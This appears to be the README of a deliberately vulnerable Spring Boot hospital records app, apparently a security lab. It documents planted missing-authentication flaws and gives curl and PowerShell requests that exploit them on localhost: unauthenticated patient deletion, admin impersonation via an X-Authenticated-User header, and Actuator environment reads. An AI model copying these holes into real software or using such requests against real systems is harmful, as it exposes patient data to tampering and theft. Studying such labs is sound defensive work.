## Java - Hospital Patient Records & Insurance Authorization System

Hospital Patient Records & Insurance Authorization System is an internal Spring Boot application that stores patient identity details, medical record updates, and insurance authorization/claims data in an H2 file-based database at `data/hospital-db.mv.db`. The platform includes patient lifecycle operations, medical case management, and insurance claim workflows with JWT authentication enforced on most sensitive API routes.

This example plants three CWE-306 vectors:

1. **Per-route `permitAll()`** on four critical endpoints (create patient, delete patient, update diagnosis, export claims), reachable with no credentials at all.
2. **Token issued but never validated (trust-header):** when no `Authorization: Bearer` token is present, `JwtAuthenticationFilter` trusts the `X-Authenticated-User` header as-is, so any caller can authenticate as any user (for example `X-Authenticated-User: admin`) and reach every other `/api/**` route. No token is issued or validated.
3. **Spring Boot Actuator over-exposure:** `management.endpoints.web.exposure.include=*` with `/actuator/**` left on `permitAll()`, exposing `/actuator/env`, `/actuator/heapdump`, and similar without authentication.

### Build

Requires Java 17+ (`java -version`).

```bash
./mvnw -q -DskipTests package
```

### Run

```bash
./mvnw spring-boot:run
```

App URL: `http://localhost:8080`

H2 console: `http://localhost:8080/h2-console`

### Browser flow

1. Open `http://localhost:8080/login`
2. Use a seeded username/password to call `/api/auth/login` and obtain a JWT
3. Use curl/Postman for API calls
4. The UI stores the token in browser storage and automatically attaches it to fetch requests (token is not shown in the UI)

### Routes


| Route                            | Method | JWT Required | Behavior                                                               |
| -------------------------------- | ------ | ------------ | ---------------------------------------------------------------------- |
| `/login`                         | GET    | NO           | Render sign-in page.                                                   |
| `/dashboard`                     | GET    | NO           | Render application shell UI (sidebar navigation).                      |
| `/admin-overview`                | GET    | NO           | Render admin overview page.                                            |
| `/h2-console`                    | GET    | NO           | H2 console.                                                            |
| `/actuator/**`                   | GET    | NO           | Management endpoints exposed via `exposure.include=*` (env, heapdump). |
| `/api/auth/login`                | POST   | NO           | Validate credentials and issue JWT token.                              |
| `/api/patients/create`           | POST   | NO           | Critical function. Creates patient records and persists to H2.         |
| `/api/patients/update`           | PUT    | YES          | Critical function. Updates patient records and persists to H2.         |
| `/api/patients/delete?id=...`    | DELETE | NO           | Critical function. Deletes patient records from H2.                    |
| `/api/patients/export`           | GET    | YES          | Critical function. Exports patient data (JSON).                        |
| `/api/medical/update-diagnosis`  | POST   | NO           | Critical function. Creates medical records and persists to H2.         |
| `/api/medical/close-case`        | POST   | YES          | Critical function. Closes a case and persists status to H2.            |
| `/api/medical/export`            | GET    | YES          | Critical function. Exports medical record data (JSON).                 |
| `/api/insurance/approve-claim`   | POST   | YES          | Critical function. Approves claims and persists to H2.                 |
| `/api/insurance/modify-coverage` | POST   | YES          | Critical function. Modifies claim coverage/status and persists to H2.  |
| `/api/insurance/export-claims`   | GET    | NO           | Critical function. Exports claim data (JSON).                          |

> The "JWT Required: YES" rows are still reachable without a real token: sending the `X-Authenticated-User` header makes `JwtAuthenticationFilter` treat the request as authenticated (vector 2).

### Seed data

Seeded on first run when the database is empty (`data/hospital-db.mv.db`).


| Username        | Email                    | Password       | Role      |
| --------------- | ------------------------ | -------------- | --------- |
| `admin`         | `admin@hospital.local`   | `Password123!` | `ADMIN`   |
| `billing_staff` | `billing@hospital.local` | `Password123!` | `BILLING` |
| `medical_staff` | `medical@hospital.local` | `Password123!` | `MEDICAL` |


### Testing exposed endpoints

Endpoints to test:

- `/api/patients/create` (no auth)
- `/api/patients/delete` (no auth)
- `/api/medical/update-diagnosis` (no auth)
- `/api/insurance/export-claims` (no auth)

#### Create a patient without authentication

**Linux / macOS:**

```bash
curl -s http://localhost:8080/api/patients/create \
  -H 'Content-Type: application/json' \
  -d '{"fullName":"Sam Taylor","dateOfBirth":"1978-01-09","nationalId":"NAT-777-000-121","insuranceNumber":"INS-7712-ZZ","address":"5 Westbridge Ln","phone":"+1-555-0199"}'
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/api/patients/create" -Method POST -ContentType "application/json" -Body '{"fullName":"Sam Taylor","dateOfBirth":"1978-01-09","nationalId":"NAT-777-000-121","insuranceNumber":"INS-7712-ZZ","address":"5 Westbridge Ln","phone":"+1-555-0199"}'
```

#### Delete a patient without authentication

**Linux / macOS:**

```bash
curl -s -X DELETE "http://localhost:8080/api/patients/delete?id=1"
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/api/patients/delete?id=1" -Method DELETE
```

#### Create a diagnosis update without authentication

**Linux / macOS:**

```bash
curl -s http://localhost:8080/api/medical/update-diagnosis \
  -H 'Content-Type: application/json' \
  -d '{"patientId":1,"diagnosis":"Follow-up visit: stable vitals","treatmentPlan":"Continue current plan, schedule labs","attendingDoctor":"Dr. Nguyen","status":"OPEN"}'
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/api/medical/update-diagnosis" -Method POST -ContentType "application/json" -Body '{"patientId":1,"diagnosis":"Follow-up visit: stable vitals","treatmentPlan":"Continue current plan, schedule labs","attendingDoctor":"Dr. Nguyen","status":"OPEN"}'
```

#### Export claims without authentication

**Linux / macOS:**

```bash
curl -s http://localhost:8080/api/insurance/export-claims
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/api/insurance/export-claims" -Method GET
```

#### Reach a "JWT required" endpoint via the trusted header (no token)

**Linux / macOS:**

```bash
curl -s http://localhost:8080/api/patients/export \
  -H "X-Authenticated-User: admin"
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/api/patients/export" -Headers @{ "X-Authenticated-User" = "admin" }
```

#### Read management/configuration data without authentication

**Linux / macOS:**

```bash
curl -s http://localhost:8080/actuator/env
```

**Windows (PowerShell):**

```powershell
Invoke-RestMethod -Uri "http://localhost:8080/actuator/env" -Method GET
```

### Notes

- Server binds to 0.0.0.0 (the vulnerable functionality is externally reachable, so the missing-authentication issue is valid).
- Database is stored at `data/hospital-db.mv.db`.
- Deleting the database file (and related `data/hospital-db.*` files) resets schema and seed data on next startup.

